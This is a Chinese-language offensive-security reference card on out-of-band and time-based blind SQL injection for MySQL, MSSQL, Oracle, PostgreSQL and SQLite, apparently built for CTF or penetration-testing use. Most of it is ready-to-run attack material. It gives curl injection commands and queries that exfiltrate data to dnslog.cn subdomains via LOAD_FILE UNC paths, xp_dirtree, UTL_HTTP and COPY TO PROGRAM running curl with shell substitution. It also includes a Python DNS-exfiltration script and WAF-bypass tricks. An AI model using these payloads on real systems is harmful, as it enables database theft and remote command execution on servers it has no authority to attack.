---
title: 带外与时间注入
categories: ["web"]
topics: ["DNS 外带", "HTTP 外带", "时间盲注", "UNC 路径", "出网受限"]
signals: ["oob", "dnslog", "load_file", "xp_dirtree", "utl_http"]
load_when: 注入点无回显、无报错，需要用 DNS/HTTP 带外或时间差取数据时加载
---

# 带外与时间注入

> **适用版本**：MySQL 5.5–8.4（Windows 才有 SMB 客户端）/ MSSQL 2012–2022 / Oracle 11g–19c / PostgreSQL 9.6–16 / SQLite 3.x；外带接收端：dnslog.cn、CEYE、interactsh、Burp Collaborator
> **最后更新**：2026-12-06
> **覆盖**：通道选型与判定顺序（in-band → error → OOB → time）、MySQL `LOAD_FILE` UNC、MSSQL `xp_dirtree`/`xp_fileexist`、Oracle `UTL_HTTP`/`UTL_INADDR`/`HTTPURITYPE`、PG `COPY TO PROGRAM`/`dblink`、各方言时间盲注差异与精度校准、出网被封时的降级方案
> **参考**：见文末「参考来源」。正文标注（已验证）＝本地复现或文档明确；（需实测）＝依赖目标权限与网络策略；（仅推测）＝合理但无证据

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

**第一信号**：注入存在但「什么都不回」——布尔两侧响应长度一致、报错被吞、时间差在抖动范围内。此时要先回答两个环境问题，而不是继续调 payload：**(1) 目标能不能出网**（DNS 优先，HTTP 次之，SMB/TCP 最后）；**(2) 数据库进程有没有发起的权限**（MySQL `FILE`、MSSQL `public`/`sysadmin`、Oracle ACL、PG `superuser`/`pg_execute_server_program`）。带外通道的失败绝大多数不是 payload 写错，而是这两条前提缺一。

判定顺序（已验证方法论）：in-band 回显 → error-based → OOB（DNS/HTTP）→ 时间盲注。时间盲注最慢，永远最后选；OOB 最快但依赖出网与权限。

**5 分钟命令清单（bash）**

```bash
# 0) 先准备接收端：注册 dnslog.cn 拿子域，或用自建权威 NS
#    dnslog.cn 页面上的 4 级子域形如 abc123.dnslog.cn，每次请求后点 Refresh 看记录

# 1) 直接测注入点的基本可执行性（以 MySQL 为例，秒级延时）
curl -s -o /dev/null -w 'base %{time_total}\n' 'http://T/?id=1'
curl -s -o /dev/null -w 'true %{time_total}\n' "http://T/?id=1'%20and%20sleep(2)--%20-"
curl -s -o /dev/null -w 'null %{time_total}\n' "http://T/?id=1'%20and%20sleep(0)--%20-"

# 2) 最省事的外带验证：UNC/DNS（MySQL 需 Windows + FILE 权限）
curl -s -o /dev/null -w '%{http_code}\n' \
  "http://T/?id=1'%20and%20(select%20load_file(concat('\\\\\\\\','v1.abc123.dnslog.cn','\\\\a')))--%20-"

# 3) 观察接收端：10s 内无记录就换通道，不要反复重试同一 payload
#    dnslog 记录形如 v1.abc123.dnslog.cn / 120.1.2.3
```

**现象 → 推断**

| 现象 | 推断 |
|---|---|
| 目标有 SQL 报错回显 | 优先 error-based，`extractvalue`/`updatexml`/`floor(rand())`，不必上 OOB |
| 布尔两侧长度/内容有稳定差异 | 用布尔盲注，速度远高于时间盲注 |
| 布尔无差异、`sleep(2)` 有稳定 2s 差 | 时间盲注可用，先确认 DB 方言再选延时函数 |
| `sleep` 被拦或函数不存在 | 换 `benchmark`/`get_lock`/`pg_sleep`/`waitfor delay`/`dbms_pipe` |
| 注入后 dnslog 10s 内出现随机子域记录 | DNS 外带可用，可直接按位带出数据 |
| UNC payload 无记录，`load_file('C:/Windows/win.ini')` 返回内容 | MySQL 在非 Windows 或无 SMB 出网，UNC 通道死路 |
| 只有 `\\host\x` 能触发 DNS 但 445 不通 | 只靠 DNS 解析记录即可，不必等 SMB 完成握手 |
| Oracle 报 `ORA-24247: network access denied by access control list` | ACL 限制，`UTL_HTTP`/`UTL_INADDR` 不可用（需 DBA 授权） |
| MSSQL `xp_dirtree` 报「拒绝访问」/找不到过程 | 扩展存储过程被收权或不存在，需换 `OPENROWSET(BULK)` |
| PG `COPY ... TO PROGRAM` 报 `must be superuser` | 无超管权限，降级到 `dblink` 或纯时间通道 |

## 核心知识点

### 1. 通道选型与前提矩阵

| 通道 | 依赖 | 速度 | 适用场景 |
|---|---|---|---|
| in-band（UNION） | 结果回显 | 最快 | 有回显位 |
| error-based | 报错回显 | 快 | 报错未被吞 |
| OOB-DNS | 目标可解析外部域名 | 快（秒级） | 无回显、无报错，但能出 DNS |
| OOB-HTTP | 目标可发起 HTTP 连接 | 中 | DNS 被限但 HTTP 通 |
| 时间盲注 | 只要 SQL 能执行 | 最慢（每 bit 数秒） | 一切被封的兜底 |

（已验证）DNS 是所有出网方式里最容易被放行的一种：多数出口策略允许 53/UDP 出站，而 80/445 常被拒。因此 **DNS 是首选外带通道，HTTP 次之，SMB/TCP 最后**。

### 2. MySQL：`LOAD_FILE` 与 UNC（仅 Windows）

语法（SQL 文本层，4 个反斜杠 = 2 个字面反斜杠）：

```sql
-- 通道验证：让 DB 去解析一个外部主机名
SELECT LOAD_FILE(CONCAT('\\\\', 'v1.abc123.dnslog.cn', '\\a'));
-- 带数据：把查询结果拼进主机名
SELECT LOAD_FILE(CONCAT('\\\\', (SELECT hex(username) FROM users LIMIT 1), '.abc123.dnslog.cn', '\\a'));
```

- 前提（需实测）：DB 运行在 **Windows**（Linux 没有 SMB 客户端路径解析，`LOAD_FILE` 只会返回 NULL）、`@@secure_file_priv` 为空串或允许该路径、当前用户有 `FILE` 权限、`max_allowed_packet` 足够。
- 局限：主机名总长 ≤ 253 字符、单标签 ≤ 63，因此**必须** `hex()` 并按 30 字符分块（`substr(hex(...),1,30)`）。
- 同族技巧：`INTO OUTFILE '\\\\host\\share\\x'` 在 Windows 上同样会触发 SMB 解析（需 `FILE` 权限且目录可写）。
- 注意：`LOAD_FILE` 读不存在的文件返回 NULL 且不报错，**不能靠返回值判断成功**，只能看接收端。

### 3. MSSQL：`xp_dirtree` / `xp_fileexist` / `xp_subdirs`

```sql
-- 最常用：触发 UNC 解析（反斜杠在 T-SQL 字面量里不转义）
EXEC master..xp_dirtree '\\v1.abc123.dnslog.cn\a';
-- 无回显注入里的写法（需要堆叠）
'; EXEC master..xp_dirtree '\\v1.abc123.dnslog.cn\a'-- -
-- 带数据
'; DECLARE @h varchar(200); SELECT @h = '\\'+(SELECT TOP 1 name FROM sys.databases)+'.abc123.dnslog.cn\a'; EXEC master..xp_dirtree @h-- -
```

- 权限：`xp_dirtree` 在多数默认安装中 `EXECUTE` 授予 `public`，普通注入权限即可触发；若被收权则需 `sysadmin` 或显式授权（需实测）。同类：`xp_fileexist`、`xp_subdirs`。
- 只发 DNS 也能成：目标解析 `v1.abc123.dnslog.cn` 后即便 445 被拒，权威 DNS 侧仍留下解析记录 —— 这正是 DNS 外带的判定依据。
- 备选：`OPENROWSET(BULK '\\host\a', SINGLE_CLOB)` 会发起 SMB 读；`xp_cmdshell 'nslookup x.attacker'` 需 `sysadmin`（需实测）。

### 4. Oracle：`UTL_HTTP` / `UTL_INADDR` / `HTTPURITYPE`

```sql
-- HTTP 外带（11g 起受 ACL 约束）
SELECT UTL_HTTP.REQUEST('http://abc123.dnslog.cn/'||(SELECT user FROM dual)) FROM dual;
-- DNS 外带（老版本常用，11g 起同样受 ACL 约束）
SELECT UTL_INADDR.GET_HOST_ADDRESS((SELECT user FROM dual)||'.abc123.dnslog.cn') FROM dual;
-- 无水印的 HTTP 读
SELECT HTTPURITYPE('http://abc123.dnslog.cn/'||(SELECT banner FROM v$version WHERE rownum=1)).GETCLOB() FROM dual;
```

- 11g+ 必须有 `DBMS_NETWORK_ACL_ADMIN` 配置的访问控制列表，否则 `ORA-24247`；`UTL_INADDR` 在 12c 后常被回收 `EXECUTE`（需实测）。
- Oracle 的注入常需要在 `SELECT` 表达式位置，且 `;` 多语句基本不可用 → OOB 是主要出口。
- 兜底：`DBMS_LDAP.INIT('ldap://x.attacker','x',80)` 也可触发解析（需 `EXECUTE` 权限，仅推测在当前版本仍可用）。

### 5. PostgreSQL：`COPY TO PROGRAM` / `dblink` / `lo_import`

```sql
-- 超管或 pg_execute_server_program 角色；无返回结果，需要独立语句
COPY (SELECT '') TO PROGRAM 'curl http://abc123.dnslog.cn/$(id -u)';
-- 注入串形态（依赖多语句可用）
'; COPY (SELECT '') TO PROGRAM 'nslookup $(whoami).abc123.dnslog.cn'-- -
-- dblink：只需扩展已安装且有 connect 权限
SELECT dblink_connect('host=abc123.dnslog.cn port=5432 dbname=x user=x password=x');
```

- `COPY ... TO PROGRAM` 必须 `superuser` 或 `pg_execute_server_program`（PG 11+）；`COPY ... FROM PROGRAM` 同理。
- `dblink`/`postgres_fdw` 只要能连外网即可用，权限门槛低得多，但要求扩展已 `CREATE EXTENSION`。
- 时间侧：`pg_sleep(5)` 最直接；`pg_sleep_for('5 s')`/`pg_sleep_until(now()+interval '5 s')` 作替代（后者权限要求需实测）。

### 6. 时间盲注的方言差异

| DB | 延时原语 | 条件化写法 | 备注 |
|---|---|---|---|
| MySQL | `SLEEP(n)`、`BENCHMARK(cnt,expr)`、`GET_LOCK('k',n)` | `AND IF(cond,SLEEP(3),0)`、`AND CASE WHEN cond THEN SLEEP(3) ELSE 0 END` | `SLEEP(0)` 立即返回；`GET_LOCK` 需另一会话持锁才阻塞 |
| MSSQL | `WAITFOR DELAY '0:0:5'`、`WAITFOR TIME 'hh:mm:ss'` | `'; IF (cond) WAITFOR DELAY '0:0:3'-- -` | 不能出现在 `SELECT` 表达式里，**必须**是独立语句 → 依赖堆叠 |
| Oracle | `DBMS_PIPE.RECEIVE_MESSAGE('a',5)`（public 可执行）、`DBMS_LOCK.SLEEP(5)`（需授权）、`DBMS_SESSION.SLEEP(5)`（12c+） | `AND 1=(CASE WHEN cond THEN dbms_pipe.receive_message('a',3) ELSE 1 END)` | `DBMS_LOCK` 常被收权；`DBMS_PIPE` 是首选 |
| PostgreSQL | `pg_sleep(5)`、`pg_sleep_for('5 s')` | `AND 1=(CASE WHEN cond THEN (SELECT 1 FROM pg_sleep(3)) ELSE 1 END)` | `pg_sleep` 返回 void，可直接放 `AND` 后 |
| SQLite | 无原生延时 | `AND 1=(CASE WHEN cond THEN randomblob(1000000000) ELSE 1 END)` | 靠重查询拖时间，阈值需现场标定 |

- 精度校准（已验证）：基线采样 5 次取中位数 `B`，条件为真采样 5 次取中位数 `T`，仅当 `T - B > 3×MAD` 才判定为真；延时取 2–3s 时信噪比最好，取 5s 以上容易被中间层超时打断。
- 逐位取数顺序：先长度（`length()`/`len()`/`lengthb()`），再逐字符比较（二分比 `ascii(substr())` 快一倍以上）。
- 加速：多线程按位并行（每线程独立连接、独立 offset），但会放大 WAF 触发概率。

## 攻击链与解题流程

### Step 1：确认注入存在且判定方言

**目的**：先拿到「可执行的 SQL 上下文」，再谈通道；否则外带 payload 全是对空打。
**命令**：

```bash
# 布尔对照：真/假条件是否产生稳定差异
curl -s -o /dev/null -w '%{size_download}\n' "http://T/?id=1'%20and%201=1--%20-"
curl -s -o /dev/null -w '%{size_download}\n' "http://T/?id=1'%20and%201=2--%20-"

# 方言探测（各自只在对应 DB 成立，报错/差异即命中）
for p in "and@@version-- -" "and 1=1;select 1-- -" "and 1=(select 1 from dual)-- -" "and 1::int=1-- -"; do
  curl -s -o /dev/null -w "%{http_code} %{size_download} ${p}\n" "http://T/?id=1'%20${p}"
done
```
**前提**：参数进入 SQL；错误信息未被完全屏蔽。
**失败分支**：全部无差异 → 该参数不是注入点或存在 WAF/预处理；带 `-- ` 无效 → 试 `#`、`/* */`、大小写与括号变体。

### Step 2：判定出网与权限

**目的**：在「DNS 可出」和「HTTP 可出」之间做选择，避免用错通道浪费请求。
**命令**：

```bash
# MySQL：先看 secure_file_priv 与权限位
#   ' and (select @@secure_file_priv)--
#   ' and (select 1 from information_schema.user_privileges where grantee=concat(char(39),user(),char(39)) and privilege_type='FILE')--
# MSSQL：看是否 sysadmin
#   '; select is_srvrolemember('sysadmin')--
# Oracle：看 ACL 是否放行（直接打 UTL_HTTP 看是否 ORA-24247）
# PG：看是否超管
#   ' and (select rolsuper from pg_roles where rolname=current_user)::int=1--
```
**前提**：有可用的盲注/布尔通道来读取这些元数据。
**失败分支**：连布尔通道都没有 → 用时间盲注逐位读；读出来权限都不够 → 直接放弃 OOB，走时间通道。

### Step 3：最小外带验证（先发一个常量）

**目的**：证明「出网」而非「取数」，把变量压到最少。
**命令**：

```bash
# MySQL（Windows）
curl -s "http://T/?id=1'%20and%20(select%20load_file('\\\\\\\\v1.abc123.dnslog.cn\\\\a'))--%20-"
# MSSQL
curl -s "http://T/?id=1';EXEC%20master..xp_dirtree%20'\\\\\\\\v1.abc123.dnslog.cn\\\\a'--%20-"
# Oracle（HTTP）
curl -s "http://T/?id=1'%20and%201=(select%201%20from%20dual%20where%20utl_http.request('http://v1.abc123.dnslog.cn/')%20is%20not%20null)--%20-"
```
**前提**：Step 2 已确认对应权限存在。
**失败分支**：接收端 10–30s 无记录 → 换通道（HTTP 转 DNS 或反之）；全部无记录 → 出网被封，进 Step 5 的时间通道。

### Step 4：分块带出数据

**目的**：把任意长度字符串切成符合 DNS 标签限制的片段，按序号回传以便重排。
**命令**：

```bash
# 每次带 30 个 hex 字符 + 序号，便于拼接与去重
for i in 0 30 60 90; do
  curl -s -o /dev/null "http://T/?id=1'%20and%20(select%20load_file(concat('\\\\\\\\',(select%20substr(hex((select%20group_concat(table_name)%20from%20information_schema.tables%20where%20table_schema=database())),%20$((i+1)),%2030)),'.${i}.abc123.dnslog.cn','\\\\a')))--%20-"
done
```
**前提**：外带通道已验证；payload 未被 WAF 拦截。
**失败分支**：个别块丢失 → 提高块序号粒度、降低并发、每块重发 3 次取多数；标签超 63 字符报错 → 减小块长到 20。

### Step 5：时间通道兜底与收敛

**目的**：出网完全封死时，用最小请求量拿关键数据（当前库名、表数、管理员密码哈希），而不是全库。
**命令**：

```bash
# 单 bit 校准：先建立基线分布，再用 3×MAD 判真
for i in 1 2 3; do curl -s -o /dev/null -w '%{time_total}\n' "http://T/?id=1'%20and%20sleep(0)--%20-"; done
for i in 1 2 3; do curl -s -o /dev/null -w '%{time_total}\n' "http://T/?id=1'%20and%20sleep(2)--%20-"; done
# 条件化取一位
curl -s -o /dev/null -w '%{time_total}\n' "http://T/?id=1'%20and%20if(ascii(substr((select%20database()),1,1))%3E109,sleep(2),0)--%20-"
```
**前提**：SQL 能执行且延时函数可用。
**失败分支**：延时差异小于抖动 → 拉长到 3s、降低并发、改用「重查询」放大（笛卡尔积/`randomblob`）；中间层超时 5s → 延时控制在 2–3s。

## 常见变体与绕过

### 变体 A：DNS 被限、HTTP 可出

Oracle 用 `UTL_HTTP`、PG 用 `COPY TO PROGRAM 'curl ...'`、MSSQL 用 `xp_cmdshell 'curl ...'`（需 sysadmin）。判定方式：在 DNS 通道死路后，直接打一个 HTTP 回连地址看接收端 web 日志。

### 变体 B：只允许出站到白名单

把数据塞进**目标同源**的可控路径（如上传点、日志接口、第三方统计域名），借「应用自己会出网」的组件（SSRF、webhook、图片抓取）中转；本质是把 OOB 改成「服务端请求伪造 + 应用侧带外」。

### 变体 D：重查询代替延时函数

`benchmark` 被拦时用笛卡尔积：MySQL `select count(*) from information_schema.columns a,information_schema.columns b,information_schema.columns c`（行数可达百万级，需实测耗时并控制规模）；SQLite 用 `randomblob(1000000000)`；Oracle 用 `all_objects` 自连接。

### 变体 E：`GET_LOCK` 型延时

MySQL：会话 A 先 `SELECT GET_LOCK('k',0)`；注入点执行 `SELECT GET_LOCK('k',3)` 会阻塞到超时。好处是不依赖 `SLEEP` 关键字（常能绕过函数黑名单），坏处是必须控制住那把锁（需实测）。

### 变体 F：OOB 与 WAF 的交互

外带 payload 通常很长且含 `concat`/`exec`，容易触发规则。对策：把常量拆进 `char()`、用 `%5c` 编码反斜杠、把 `xp_dirtree` 写成 `master..xp_dirtree` 或 `EXEC('master..xp_dir'+'tree')`，见 `web-sqli-waf-bypass.md`。

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本 | 用途 |
|---|---|---|
| curl | 8.x | 手工验证、计时采样 |
| python | 3.10+ | 分块外带、时间盲注自动化 |
| requests | 2.31+ | 会话保持与外带轮询 |
| dnslog.cn / CEYE / interactsh | 在线服务 | DNS/HTTP 接收端 |
| sqlmap | 1.8.x | `--dns-domain`、`--technique=UT` 自动化 |

（已验证）sqlmap 支持 `--dns-domain=abc123.dnslog.cn` 走 DNS 外带，但要求目标能解析该域并且 DB 有对应权限，失败时不会给出明确原因，需手工先验证通道。

### 模板 1：DNS 外带分块取数（python）

```python
#!/usr/bin/env python3
"""按 30 字符 hex 分块，把数据塞进 DNS 标签带出。
用法: python3 dns_exfil.py 'http://T/?id=1' 'abc123.dnslog.cn' '<内层 SQL，返回单值>'
接收端需人工/接口轮询（dnslog.cn 页面 Refresh 或 CEYE API）。
"""
import sys
import time
import requests

base, domain, inner_sql = sys.argv[1], sys.argv[2], sys.argv[3]
sess = requests.Session()
collected = {}

def probe(offset, chunk=30):
    expr = (f"(select substr(hex(({inner_sql})),{offset + 1},{chunk}))")
    payload = (f"' and (select load_file(concat('\\\\\\\\',{expr},"
               f"'.{offset}.{domain}','\\\\a')))-- -")
    try:
        sess.get(base + payload, timeout=10)
    except requests.RequestException as exc:
        print(f"[!] offset={offset} request error: {exc}")
    time.sleep(0.3)

for i in range(0, 240, 30):
    probe(i)
print("已发送 8 个块；到接收端按 <offset> 前缀拼接 hex，再 bytes.fromhex() 还原。")
print("若某块缺失，只重发该 offset，不要重发全部（避免噪声淹没有效记录）。")
```

### 模板 2：时间盲注精度校准（python）

```python
#!/usr/bin/env python3
"""用中位数 + MAD 判定延时真假: python3 time_probe.py 'http://T/?id=1' 8"""
import sys
import statistics
import requests

base, rounds = sys.argv[1], int(sys.argv[2])
s = requests.Session()

def med(payload):                      # 返回 (中位数, MAD)
    xs = [s.get(base + payload, timeout=30).elapsed.total_seconds() for _ in range(rounds)]
    m = statistics.median(xs)
    return m, statistics.median([abs(x - m) for x in xs]) or 0.01

(mb, _), (mt, mad) = med("' and sleep(0)-- -"), med("' and sleep(2)-- -")
print(f"base={mb:.3f} true={mt:.3f} delta={mt-mb:.3f} 3MAD={3*mad:.3f}",
      "-> 可用" if mt - mb > 3 * mad else "-> 信噪比不足，拉长延时")
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
|---|---|---|
| 在 Linux MySQL 上打 `LOAD_FILE('\\\\host\\a')` | 永远 NULL、接收端无记录 | 先读 `@@version_compile_os`，非 Windows 直接放弃 UNC |
| 把 `LOAD_FILE` 返回值当成功标志 | 明明无记录却以为「已带出」 | 只以接收端记录为唯一判据 |
| 反斜杠转义层数写错 | SQL 语法错或路径变成单反斜杠 | SQL 文本里要 4 个 `\` 表示 UNC 的 2 个；URL 里是 `%5c` |
| Oracle 忽略 ACL | 报 `ORA-24247` 后仍反复重试 | 命中即换 `DBMS_PIPE` 时间通道或放弃 HTTP |
| MSSQL `WAITFOR` 塞进 SELECT | 语法错，误判「不支持时间盲注」 | 必须独立语句 + 堆叠：`'; IF(cond) WAITFOR DELAY '0:0:3'-- -` |
| 延时取 5s 以上 | 网关 504/连接被断，样本缺失 | 控制在 2–3s，靠多次采样而非单次长延时 |
| 单次时间差就判真 | 网络抖动误判，脚本跑偏 | 5 次取中位数 + MAD 三倍阈值（见模板 2） |
| DNS 标签超 63 字符 | 记录被截断或解析失败 | 块长 ≤ 30 hex 字符，并按 offset 排序重组 |
| 无脑全量跑时间盲注 | 数小时不收敛、触发封禁 | 先读长度与库名，只取关键字段 |

## 进阶方向

- **协议层外带**：Oracle `DBMS_LDAP`、MSSQL `OPENROWSET(BULK)`、MySQL `INTO OUTFILE` 到 UNC，都是在 HTTP 被封时仍能触发的通道。
- **带宽优化**：一次 DNS 带多个标签（`a.b.c.attacker` → 三段各 30 字符）；HTTP 通道一次带整行数据，优先取 HTTP。
- **与 WAF 结合**：外带 payload 的常量与函数名做拆分/编码，见 `web-sqli-waf-bypass.md`；写入点可以被 WAF 放行、读取点再触发，见 `web-sqli-second-order.md`。
- **盲注加速**：二分 + 多线程 + 结果缓存；对 MySQL 可先用 `group_concat` 把多行合并成一次传输。

## 参考来源

1. MySQL 8.0 Reference – String Functions（`LOAD_FILE` 语义与权限） — https://dev.mysql.com/doc/refman/8.0/en/string-functions.html#function_load-file（访问于 2026-12-06）
2. Microsoft Learn – xp_dirtree (Transact-SQL) — https://learn.microsoft.com/en-us/sql/relational-databases/system-stored-procedures/xp-dirtree-transact-sql（访问于 2026-12-06）
3. Microsoft Learn – WAITFOR (Transact-SQL) — https://learn.microsoft.com/en-us/sql/t-sql/language-elements/waitfor-transact-sql（访问于 2026-12-06）
4. Oracle Database 19c – UTL_HTTP 包参考 — https://docs.oracle.com/en/database/oracle/oracle-database/19/arpls/UTL_HTTP.html（访问于 2026-12-06）
5. Oracle Database 19c – DBMS_NETWORK_ACL_ADMIN — https://docs.oracle.com/en/database/oracle/oracle-database/19/arpls/DBMS_NETWORK_ACL_ADMIN.html（访问于 2026-12-06）
6. PostgreSQL – COPY（`TO PROGRAM` 权限要求） — https://www.postgresql.org/docs/current/sql-copy.html（访问于 2026-12-06）
7. PostgreSQL – Date/Time Functions（`pg_sleep` 系列） — https://www.postgresql.org/docs/current/functions-datetime.html（访问于 2026-12-06）
8. PortSwigger – Blind SQL injection — https://portswigger.net/web-security/sql-injection/blind（访问于 2026-12-06）
9. PortSwigger – SQL injection cheat sheet（各 DB 延时与元数据语法对照） — https://portswigger.net/web-security/sql-injection/cheat-sheet（访问于 2026-12-06）
